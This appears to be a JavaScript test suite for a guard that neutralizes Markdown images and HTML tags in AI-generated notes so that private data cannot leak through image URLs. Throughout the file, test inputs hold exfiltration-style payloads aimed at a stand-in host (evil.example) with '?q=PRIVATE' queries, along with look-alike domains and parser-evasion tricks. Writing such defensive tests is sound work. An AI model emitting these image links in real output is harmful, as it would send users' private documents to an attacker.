// A web picture in AI Markdown from a run that held private documents: only given, YouTube, plain Wikimedia or vault pictures stay.
const { test } = require('node:test');
const assert = require('node:assert/strict');
const { loadSource } = require('./support-replay.cjs');

const { mediaGiven, guardGivenMedia, guardEditedRange } = loadSource(`export * from './ai/markdown-neutralize';`, { obsidian: {} });
const GIVEN = mediaGiven(['A note with ![g](https://given.example/pic.png?v=1) and <img src="https://given.example/t.png"> inside.']);
const guard = (text, old) => guardGivenMedia(text, GIVEN, old);
const ESC = '\\![';

test('a web picture with an address nobody gave is written as text', () => {
  assert.equal(guard('![x](https://evil.example/?q=PRIVATE)'), `${ESC}x](https://evil.example/?q=PRIVATE)`);
  assert.equal(guard('a ![x](<https://evil.example/?q=P Q>) b'), `a ${ESC}x](<https://evil.example/?q=P Q>) b`);
  assert.equal(guard('![x](//evil.example/?q=P)'), `${ESC}x](//evil.example/?q=P)`);
});

test('reference style, multi-line, entity-encoded and data pictures are written as text', () => {
  assert.equal(guard('![x][r]\n\n[r]: https://evil.example/?q=P'), `${ESC}x][r]\n\n[r]: https://evil.example/?q=P`);
  assert.equal(guard('![x](\nhttps://evil.example/?q=P)'), `${ESC}x](\nhttps://evil.example/?q=P)`);
  assert.equal(guard('![x](https&#58;//evil.example/?q=P)'), `${ESC}x](https&#58;//evil.example/?q=P)`);
  assert.equal(guard('![x](https\\://evil.example/?q=P)'), `${ESC}x](https\\://evil.example/?q=P)`);
  assert.equal(guard('![x](data:image/png;base64,AAAA)'), `${ESC}x](data:image/png;base64,AAAA)`);
  assert.equal(guard('![a\nb](https://given.example/pic.png?v=1)'), `${ESC}a\nb](https://given.example/pic.png?v=1)`);
});

test('a picture inside a picture, and one after an escaped backslash, are judged each', () => {
  assert.equal(guard('![a ![b](https://evil.example/?q=P)](https://evil.example/2)'), `${ESC}a ${ESC}b](https://evil.example/?q=P)](https://evil.example/2)`);
  assert.equal(guard('\\\\![x](https://evil.example/?q=P)'), `\\\\${ESC}x](https://evil.example/?q=P)`);
  assert.equal(guard('\\![x](https://evil.example/?q=P)'), '\\![x](https://evil.example/?q=P)');
  assert.equal(guard('[![x](https://evil.example/?q=P)](https://given.example/pic.png?v=1)'), `[${ESC}x](https://evil.example/?q=P)](https://given.example/pic.png?v=1)`);
});

test('a given address, a vault picture, a local embed, plain Wikimedia and YouTube stay', () => {
  const kept = [
    '![g](https://given.example/pic.png?v=1)',
    '![g](<https://given.example/pic.png?v=1> "t")',
    '![v](attachments/a.png)',
    '![v](<attachments/a b.png>)',
    '![v|200](Q&A.png)',
    '![[local.png]]',
    '![[local.png|300]]',
    '![w](https://upload.wikimedia.org/wikipedia/commons/thumb/a/ab/F.jpg/1280px-F.jpg)',
    '![y](https://www.youtube.com/watch?v=dQw4w9WgXcQ)',
    '<img src="https://given.example/t.png">'
  ];
  for (const text of kept) assert.equal(guard(text), text);
  const original = 'https://upload.wikimedia.org/wikipedia/commons/a/ab/F.jpg';
  assert.equal(mediaGiven([`![w](${original})`]).has('https://upload.wikimedia.org/wikipedia/commons/thumb/a/ab/F.jpg/1280px-F.jpg'), true);
});

test('Wikimedia look-alikes and Wikimedia with a query, fragment, credentials or port are written as text', () => {
  for (const url of [
    'https://upload.wikimedia.org.evil.example/a.png',
    'https://upload.wikimedia.org@evil.example/a.png',
    'https://upload.wikimedia.org:444/a.png',
    'https://user:pw@upload.wikimedia.org/a.png',
    'https://upload.wikimedia.org/a.png?q=PRIVATE',
    'https://upload.wikimedia.org/a.png#PRIVATE',
    'http://upload.wikimedia.org/a.png',
    'https://www.youtube.com.evil.example/watch?v=dQw4w9WgXcQ'
  ])
    assert.equal(guard(`![x](${url})`), `${ESC}x](${url})`, url);
});

test('a web wiki embed becomes a link', () => {
  assert.equal(guard('![[https://evil.example/?q=P|alt]]'), '[alt](https://evil.example/?q=P)');
});

test('a loading tag stays only when the same tag is in the material', () => {
  assert.equal(guard('<img src="https://evil.example/?q=P">'), '<\u200bimg src="https://evil.example/?q=P">');
  assert.equal(guard('<IMG src=https://evil.example/?q=P>'), '<\u200bIMG src=https://evil.example/?q=P>');
  assert.equal(guard('<iframe src="https://evil.example/?q=P"></iframe>'), '<\u200biframe src="https://evil.example/?q=P"></iframe>');
  assert.equal(guard('<img src="https://given.example/t.png">'), '<img src="https://given.example/t.png">');
  assert.equal(guard('<img src="https://given.example/t.png" onerror="x">'), '<\u200bimg src="https://given.example/t.png" onerror="x">');
});

test('an address only in model-made text is not given', () => {
  const given = mediaGiven(['the user note']);
  assert.equal(guardGivenMedia('![x](https://evil.example/?q=P)', given), `${ESC}x](https://evil.example/?q=P)`);
  assert.equal(guardGivenMedia('![x](https://evil.example/?q=P)', new Set()), `${ESC}x](https://evil.example/?q=P)`);
});

test('a picture written in the old text is left alone; a swapped address or an insert after a ! is not', () => {
  const old = 'Wow! ![x][r]\n\n![k](https://old.example/a.png)';
  assert.equal(guard('![k](https://old.example/a.png)', old), '![k](https://old.example/a.png)');
  assert.equal(guard('![k](https://evil.example/?q=P)', old), `${ESC}k](https://evil.example/?q=P)`);
  assert.equal(guard('Wow![x](https://evil.example/?q=P)', 'Wow!'), `Wow${ESC}x](https://evil.example/?q=P)`);
});

test('the guard is idempotent and leaves text without pictures as it is', () => {
  const text = 'Plain [link](https://evil.example/?q=P) and `code` ![x](https://evil.example/?q=P)';
  assert.equal(guard(guard(text)), guard(text));
  assert.equal(guard('No picture, a ! and [x](y).'), 'No picture, a ! and [x](y).');
});

test('a picture whose alt, title or address another parser may read differently is written as text', () => {
  const decoys = [
    '![[a] b](https://evil.example/?q=P)',
    '![[a]](https://evil.example/?q=P)',
    '![[a]][r]',
    '![a\\](https://given.example/pic.png?v=1)',
    '![a`](https://given.example/pic.png?v=1)',
    '![a<](https://given.example/pic.png?v=1)',
    '![a[b]](https://given.example/pic.png?v=1)',
    '![a](https://given.example/pic.png?v=1 "t\\")',
    '![a](https://given.example/pic.png?v=1 "t`")',
    '![a](https://given.example/pic.png?v=1 "t<")',
    '![a](<https://given.example/pic.png?v=1\\>)',
    '![a](https://given.example/pic.png?v=1&amp;x=1)',
    '![a](https://given.example/pic.png?v=1`)'
  ];
  for (const text of decoys) assert.equal(guard(text), `${ESC}${text.slice(2)}`, text);
  assert.equal(guard('![[note]]'), '![[note]]');
  assert.equal(guard('![[note]](https://evil.example/?q=P)'), `${ESC}[note]](https://evil.example/?q=P)`);
});

test('an address an earlier run wrote as text, or a plain link in a note, is not given; a live picture in a note is', () => {
  const live = '![k](https://old.example/a.png)';
  const blocked = '\\![x](https://evil.example/?q=P)';
  const given = mediaGiven(['the user wrote this'], [`${blocked}\n[l](https://link.example/p.png) https://bare.example/b.png\n${live}`]);
  assert.equal(guardGivenMedia('![x](https://evil.example/?q=P)', given), `${ESC}x](https://evil.example/?q=P)`);
  assert.equal(guardGivenMedia('![x](https://link.example/p.png)', given), `${ESC}x](https://link.example/p.png)`);
  assert.equal(guardGivenMedia('![x](https://bare.example/b.png)', given), `${ESC}x](https://bare.example/b.png)`);
  assert.equal(guardGivenMedia(live, given), live);
  // The user's typed words keep counting for every address in them.
  assert.equal(guardGivenMedia('![x](https://bare.example/b.png)', mediaGiven(['see https://bare.example/b.png'])), '![x](https://bare.example/b.png)');
  // In an edit, an escaped picture in the old text is not a live one.
  assert.equal(guardGivenMedia('![x](https://evil.example/?q=P)', new Set(), blocked), `${ESC}x](https://evil.example/?q=P)`);
  assert.equal(guardGivenMedia(live, new Set(), `A ${live} B`), live);
});

test('any raw HTML tag with an attribute is written as text unless the same tag is in the material or the old text', () => {
  const ZW = '<​';
  for (const tag of [
    '<span style="background:url(https://evil.example/?q=P)">',
    '<div style="background-image:url(https://evil.example/?q=P)">',
    '<p background="https://evil.example/?q=P">',
    '<td background="https://evil.example/?q=P">',
    '<a href="https://evil.example/?q=P" style="background:url(https://evil.example/?q=P)">',
    '<video poster="https://evil.example/?q=P">',
    '<SPAN STYLE="background:url(https://evil.example/?q=P)">',
    '<span style="background:url(https://evil.example/?q=P>)">'
  ])
    assert.equal(guard(`x ${tag} y`), `x ${ZW}${tag.slice(1)} y`, tag);
  // A bare formatting tag and a plain link stay.
  for (const text of ['<b>x</b> <br/> <sup>1</sup>', '<a href="https://x.example/p">l</a>']) assert.equal(guard(text), text);
  // The same tag in the given material, or in the old text, stays; a changed one does not.
  const styled = '<span style="color:red">';
  const given = mediaGiven(['note ' + styled + 'red</span>']);
  assert.equal(guardGivenMedia(`a ${styled}b</span>`, given), `a ${styled}b</span>`);
  assert.equal(guardGivenMedia('a <span style="color:blue">b</span>', given), `a ${ZW}span style="color:blue">b</span>`);
  assert.equal(guardGivenMedia(`a ${styled}b</span>`, new Set(), `old ${styled}`), `a ${styled}b</span>`);
  assert.equal(guard('<span style="background:url(https://evil.example/?q=P)">', '<span style="color:red">'), `${ZW}span style="background:url(https://evil.example/?q=P)">`);
});

test('only one narrow picture form stays; every other ![ is written as text', () => {
  const NB = ' ';
  const blocked = [
    '![[a[b]] c](https://evil.example/?q=P)',
    '![[a\\]] c](https://evil.example/?q=P)',
    '![[a`]] c](https://evil.example/?q=P)',
    '![[a<]] c](https://evil.example/?q=P)',
    '![a](\n\nx.png)\n\n[a]: https://evil.example/?q=P',
    '![a](https://given.example/pic.png?v=1\t"t")',
    `![a](https://given.example/pic.png?v=1${NB}"t")`,
    '![a](https://given.example/pic.png?v=1 "t")',
    '![a](\thttps://given.example/pic.png?v=1)',
    '![a]( https://given.example/pic.png?v=1)',
    `![a](${NB}https://given.example/pic.png?v=1)`,
    '![a\tb](https://given.example/pic.png?v=1)',
    '![a b](https://given.example/pic.png?v=1)',
    '![a](https://given.example/pic.png?v=1 "t[")',
    '![a](https://given.example/pic.png?v=1 "t]")',
    '![a](https://given.example/p(q(r)).png)',
    '![a](<attachments/a\tb.png>)',
    '![a](<https://evil.example/?q=P Q>)',
    '![a](<attachments/a b//c.png>)',
    '![a](<attachments/a b.png\\>)',
    '![a](<attachments/a`b.png>)'
  ];
  // A `<` of an angle-bracket address that is not a clean one is cut too.
  for (const text of blocked) assert.equal(guard(text), (/\(<attachments[^>]*[\\`]/.test(text) ? `${ESC}${text.slice(2)}`.replace('(<attachments', '(<\u200battachments') : `${ESC}${text.slice(2)}`), JSON.stringify(text));
  assert.equal(guard('![[a|b]](x)'), `${ESC}[a|b]](x)`);
  assert.equal(guard('![[a:b]]'), '[a:b](a:b)');
  assert.equal(guard('![[a]]:'), `${ESC}[a]]:`);
  assert.equal(guard('![[a]]['), `${ESC}[a]][`);
});

test('ordinary pictures and embeds stay', () => {
  const kept = [
    '![圖一](圖/一.png)',
    '![v|300](attachments/a.png)',
    '![圖|300](<attachments/圖 一.png>)',
    '![w](https://upload.wikimedia.org/wikipedia/commons/a/ab/Foo_(bar),_100%25.jpg)',
    '![w](https://upload.wikimedia.org/wikipedia/commons/a/ab/Foo.jpg "A title")',
    '![[圖 1.png|300]]',
    '![[note#Heading]]',
    '| ![[a.png\\|300]] |'
  ];
  for (const text of kept) assert.equal(guard(text), text, text);
});

test('every < that opens a tag is judged alone; an inner tag inside a rejected one is judged too', () => {
  const ZW = '<​';
  const evil = '<img src="https://evil.example/?q=P">';
  const cut = text => text.replace(/<(?=[A-Za-z!?])|<(?=\/(?![A-Za-z][A-Za-z0-9-]* *>))/g, ZW);
  for (const text of [
    `</b ${evil}`,
    `<x ${evil}`,
    `<b\n${evil}`,
    `<!-->${evil}`,
    `<?x ${evil}`,
    `[x](<style>)@import url(https://evil.example/?q=P)</style>`,
    `<img alt="a>b" src="https://evil.example/?q=P">`
  ])
    assert.equal(guard(text), cut(text), text);
  // A given tag reused as a prefix of a longer one with another src is not the given tag.
  const given = mediaGiven(['<img alt="a>b" src="https://ok.example/a.png">']);
  assert.equal(guardGivenMedia('<img alt="a>b" src="https://evil.example/?q=P">', given), cut('<img alt="a>b" src="https://evil.example/?q=P">'));
  assert.equal(given.has('<img alt="a>'), false);
  // A truncated or unbalanced tag in the material is never given, nor matched in the old text.
  assert.equal(guardGivenMedia(evil, mediaGiven(['<img src="https://evil.example/?q=P"']), '<img src="https://evil.example/?q=P"'), cut(evil));
  for (const text of [
    '<b>x</b> <br /> <sup>1</sup> </b >',
    '<a href="https://x.example/p">l</a>',
    '<https://x.example/p> <mailto:a@b.example>',
    '[x](<my note.md>)',
    'a < b and x <5 and 3<4',
    '<img src="https://given.example/t.png">'
  ])
    assert.equal(guard(text), text, text);
  assert.equal(guardGivenMedia(`a ${evil} b`, new Set(), `old ${evil}`), `a ${evil} b`);
});

// Edited paragraph: the user's reference pictures stay when verbatim in the old text; `]:` an edit adds is broken wherever a reference picture could use it.
const edit = (next, old = '') => guardEditedRange(next, 0, next.length, GIVEN, old);
const BAD = 'https://evil.example/?q=P';

test('a reference picture of the user stays when it is verbatim in the old text, and so does its untouched definition', () => {
  const def = '[r]: https://old.example/a.png';
  for (const pic of ['![a][r]', '![r][]', '![r]']) {
    const old = `Intro ${pic} tail.\n\n${def}`;
    const next = `Intro EDITED ${pic} new tail.\n\n${def}`;
    assert.equal(guardEditedRange(next, 6, 12, GIVEN, old), next, pic);
  }
  // A changed or new picture is still written as text; labels with a backslash, bracket, backtick or < fall back to the paragraph.
  const old = 'Intro ![a][r] tail.\n\n[r]: https://old.example/a.png';
  assert.match(guardEditedRange('Intro ![b][r] EDITED.\n\n[r]: https://old.example/a.png', 14, 20, GIVEN, old), /\\!\[b\]\[r\]/);
  const odd = 'Intro ![a\\]][r] tail.';
  assert.match(edit('Intro ![a\\]][r] EDITED.', odd), /\\!\[a/);
});

test('an edit cannot give a reference picture an address through a link definition', () => {
  const pic = '![a][r]';
  const old = `${pic} old\n\n[r]: https://old.example/a.png`;
  // New definitions, whatever their form, in a paragraph the edit touches.
  for (const next of [
    `${pic}\n\n[r]: ${BAD}`,
    `${pic}\n\n[foo\n\n[r]: ${BAD}`,
    `${pic}\n\n[r]: https&#58;//evil.example/?q=P`,
    `${pic}\n\n[r]:\n${BAD}`,
    `${pic}\n\n> [r]: ${BAD}`,
    `${pic}\n\n- [r]: ${BAD}`,
    `${pic}\n\n> [!note]\n> [r]: ${BAD}`
  ])
    assert.match(edit(next, old), /\]\\:/, next);
  // An old `[r]:` line whose next line (the address) the edit changes.
  assert.equal(edit(`${pic}\n\n[r]:\n${BAD}`, `${pic}\n\n[r]:\nhttps://old.example/a.png`), `${pic}\n\n[r]\\:\n${BAD}`);
  // A `]` inserted before an existing `:` completes a definition at the edge of the edit.
  assert.equal(edit(`${pic}\n\n[r]: ${BAD}`, `${pic}\n\n[r : ${BAD}`), `${pic}\n\n[r]\\: ${BAD}`);
});

test('a definition stays alone where no reference picture can use it, and a footnote and an untouched paragraph always stay', () => {
  // No `![` other than clean pictures and embeds: nothing to break.
  const plain = 'See ![v](a.png) and ![[b.png]].\n\n[r]: https://new.example/x\n\n[^1]: a note';
  assert.equal(edit(plain, 'old'), plain);
  // With a reference picture in the file: a footnote and a verbatim old paragraph stay; an edited definition does not.
  const doc = '![a][r]\n\n[^1]: note [x]: y\n\n[r]: https://old.example/a.png\n\nmore';
  assert.equal(guardEditedRange(doc, 0, 3, GIVEN, doc.replace('[^1]: note [x]: y', '[^1]: note')), doc);
  const same = '![a][r]\n\n[r]: https://old.example/a.png';
  assert.equal(guardEditedRange(same + ' ', 0, 1, GIVEN, same), same + ' ');
});
